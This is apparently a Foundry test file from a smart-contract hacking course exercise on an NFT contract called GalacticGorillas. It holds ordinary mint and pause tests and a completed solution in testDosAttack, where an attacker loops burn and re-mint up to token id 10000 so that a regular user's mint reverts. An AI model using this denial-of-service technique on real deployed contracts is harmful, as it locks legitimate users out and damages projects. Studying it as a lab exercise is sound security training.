// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/Vm.sol";
import "../../src/dos-4/GalacticGorillas.sol";
import "../../src/dos-4/GalacticGorillasAttack.sol";


contract TestDOS4 is Test {

    uint256 constant MINT_PRICE = 1 ether;

    address deployer = makeAddr("deployer");
    address user = makeAddr("user");
    address attacker = makeAddr("attacker");

    GalacticGorillas nft;

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */

        // Deal ETH to attacker
        vm.deal(attacker, 2.5 ether);

        // Deal ETH to user
        vm.deal(user, 100 ether);

        // Deploy the nft contract
        vm.startPrank(deployer);
        nft = new GalacticGorillas();
        vm.stopPrank();
    }
    
    function testSuccessMinting() public {
        // Get the deployer's balance before minting
        uint256 deployerBalanceBefore = address(deployer).balance;

        // User mints 2 NFTs
        vm.startPrank(user);
        nft.mint{value: MINT_PRICE * 2}(2);

        // Check that the user has 2 NFTs
        assertEq(nft.balanceOf(user), 2);
        assertEq(nft.ownerOf(1), user);
        assertEq(nft.ownerOf(2), user);

        // Check that the deployer has received the mint price
        assertEq(address(deployer).balance, deployerBalanceBefore + MINT_PRICE * 2);
    }

    function testMintingFailure() public {
        // User tries to mint 20 NFTs
        vm.startPrank(user);
        vm.expectRevert("wrong _mintAmount");
        nft.mint(20);

        // User tries to mint 1 NFT
        vm.expectRevert("not enough ETH");
        nft.mint(1);

        // User mints 2 NFTs
        nft.mint{value: MINT_PRICE * 2 }(2);
        vm.expectRevert("exceeded MAX_PER_WALLET");
        nft.mint{value: MINT_PRICE * 4 }(4);
    }

    function testPause() public {
        // User tries to pause the contract without being owner
        vm.startPrank(user);
        vm.expectRevert("Ownable: caller is not the owner");
        nft.pause(true);

        // Deployer pauses the contract
        vm.startPrank(deployer);
        nft.pause(true);
        vm.expectRevert("contract is paused");
        vm.startPrank(user);
        nft.mint{value: MINT_PRICE * 2 }(2);

        // Deployer unpauses the contract
        vm.startPrank(deployer);
        nft.pause(false);

        // User mints 1 NFT
        vm.startPrank(user);
        nft.mint{value: MINT_PRICE * 1 }(1);

        // Check that the user has 1 NFT
        assertEq(nft.balanceOf(user), 1);
    }

    function testDosAttack() public {
        /** CODE YOUR SOLUTION HERE */
        /*vm.startPrank(attacker);

        GalacticGorillasAttack attackContract = new GalacticGorillasAttack();
        vm.deal(address(attackContract), 5 ether);
        // Attacker mints 5 NFTs to reach the MAX_PER_WALLET limit
        attackContract.attack(address(nft));
        vm.stopPrank();
        /*
        */
        vm.startPrank(attacker);
        nft.mint{value: MINT_PRICE * 2}(2);
        assertEq(nft.ownerOf(2), attacker);
        //nft.burn(2);
        
        for(uint16 i = 2; i < 10000; i++) {
            nft.burn(i);

            nft.mint{value: MINT_PRICE * 1}(1);
        }
        vm.stopPrank();

        /** SUCCESS CONDITIONS */
        
        vm.startPrank(user);
        vm.expectRevert();
        // User can't mint nfts even though he is eligable for 2 additional mints
        nft.mint{value: MINT_PRICE}(1);
    }
}
